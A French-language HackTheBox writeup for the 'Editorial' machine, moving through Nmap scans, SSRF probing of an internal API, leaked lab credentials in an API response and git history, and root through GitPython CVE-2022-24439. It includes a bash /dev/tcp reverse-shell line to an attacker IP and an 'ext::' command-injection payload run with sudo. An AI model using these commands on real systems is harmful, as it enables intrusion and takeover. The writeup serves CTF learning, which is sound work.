---
description: >-
  Editorial HackTheBox Easy Linux machine writeup covering SSRF, Git Log, and Git Python, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Editorial HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Editorial" %}

{% hint style="warning" %}
**Skills:**

* SSRF
* Git Log
* Git Python
{% endhint %}

## Reconnaissance: <a href="#reconnaissance" id="reconnaissance"></a>

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2227).png" alt=""><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (1478).png" alt=""><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.20 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1479).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le presse-papiers.

<figure><img src="../../../.gitbook/assets/image (1480).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80,22 10.10.11.20 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1481).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/image (1482).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{5A3E0C8C-D1A1-4B9E-87F0-BFC9F3511BE6}.png" alt=""><figcaption></figcaption></figure>

## Vulnerability [SSRF](../../../web-vulnerabilities/owasp-top-10-vulnerabilities/vulnerability-server-side-request-forgery-ssrf.md):

Le bouton "Parcourir" nous permet de télécharger un fichier supposé être une image représentant la couverture d'un livre. Tandis que le champ de texte "URL de couverture liée à votre livre" permet de saisir une URL afin qu'elle soit consultée par le service et qu'une image puisse être téléchargée.

<figure><img src="../../../.gitbook/assets/image (2232).png" alt=""><figcaption></figcaption></figure>

#### **Ouverture de** [**BurpSuite** ](https://hacking-notes-jordan.gitbook.io/notes/autres/burpsuite)**:**

Lorsqu'une image est téléchargée sur le serveur, un lien vers son emplacement de stockage est fourni.

<figure><img src="../../../.gitbook/assets/image (2233).png" alt=""><figcaption></figcaption></figure>

Nous procédons ensuite à une attaque par force brute sur les 65 535 ports et constatons que seul le port 5000 renvoie une réponse différente.

<figure><img src="../../../.gitbook/assets/image (2234).png" alt=""><figcaption></figcaption></figure>

En vérifiant le contenu du port interne 5000, nous découvrons qu'il permet de télécharger un fichier.

<figure><img src="../../../.gitbook/assets/image (2235).png" alt=""><figcaption></figcaption></figure>

Ce fichier, au format JSON, répertorie des API internes avec leurs routes associées. Parmi elles, la route `message/authors` semble particulièrement critique.

<figure><img src="../../../.gitbook/assets/image (2238).png" alt=""><figcaption></figcaption></figure>

Avec BurpSuite, nous accédons donc au fichier via le port 5000 à l'adresse suivante :

```url
http://127.0.0.1:5000/api/latest/metadata/messages/authors
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2240).png" alt=""><figcaption></figcaption></figure></div>

<figure><img src="../../../.gitbook/assets/image (2241).png" alt=""><figcaption></figcaption></figure>

Dans ce fichier, nous trouvons également un utilisateur et un mot de passe en clair `dev:dev080217_devAPI!@`

<figure><img src="../../../.gitbook/assets/image (2242).png" alt=""><figcaption></figcaption></figure>

Nous tentons alors de nous connecter en `SSH` via le port 22, qui est bien ouvert, et réussissons à obtenir le flag utilisateur.

<figure><img src="../../../.gitbook/assets/image (2239).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation: <a href="#elevation-de-privileges" id="elevation-de-privileges"></a>

#### Après avoir accédé au serveur Linux, il est recommandé d'exécuter les commandes suivantes dans le terminal pour optimiser l'efficacité et le confort de travail :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

En naviguant vers la racine du système, on constate la présence de deux utilisateurs : **dev** et **prod**.

<figure><img src="../../../.gitbook/assets/image (1465).png" alt="" width="543"><figcaption></figcaption></figure>

L'utilisateur **dev** possède deux dossiers visibles et un dossier caché nommé "git". En exécutant la commande `git log`, on observe deux commits distincts.

<figure><img src="../../../.gitbook/assets/image (1464).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1466).png" alt=""><figcaption></figcaption></figure>

Parmi ces commits, le mot de passe de l'utilisateur **prod** apparaît en clair : `prod:080217_Producti0n_2023!@`.

<figure><img src="../../../.gitbook/assets/image (1467).png" alt=""><figcaption></figcaption></figure>

Nous nous connectons ensuite via SSH en tant qu'utilisateur **prod**.

<figure><img src="../../../.gitbook/assets/image (1468).png" alt=""><figcaption></figcaption></figure>

### Sudoers:

En exécutant la commande `sudo -l`, on découvre que nous avons la possibilité d'exécuter un script en tant que **root**.

<figure><img src="../../../.gitbook/assets/image (1470).png" alt=""><figcaption></figcaption></figure>

Une version vulnérable de la bibliothèque Git, identifiée par la fonction `clone_from`, est présente. En affichant la liste des packages Python avec `pip3 list`, on remarque que **GitPython 3.1.29** est installé, une version connue pour la vulnérabilité **CVE-2022-24439**, qui permet l'exécution de code arbitraire. Cette faille peut être exploitée ainsi :

<figure><img src="../../../.gitbook/assets/image (1471).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/gitpython-developers/GitPython/issues/1515" %}

Nous allons créer un script d'exploit dans le répertoire temporaire pour obtenir un reverse shell :

```bash
bash -i >& /dev/tcp/10.10.14.139/4444 0>&1
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1475).png" alt=""><figcaption></figcaption></figure></div>

Ensuite, sur notre machine, nous écoutons sur le port 4444 à l'aide de **netcat**

<figure><img src="../../../.gitbook/assets/image (1474).png" alt="" width="502"><figcaption></figcaption></figure>

Enfin, nous exécutons le binaire avec **sudo**, en y ajoutant notre payload:

```
ext::sh -c bash% /tmp/shell
```

{% code overflow="wrap" fullWidth="true" %}
```bash
sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c bash% /tmp/shell'
```
{% endcode %}

### Flag root : )

<div align="right"><figure><img src="../../../.gitbook/assets/image (1476).png" alt=""><figcaption></figcaption></figure></div>

<figure><img src="../../../.gitbook/assets/image (1416).png" alt="" width="563"><figcaption></figcaption></figure>
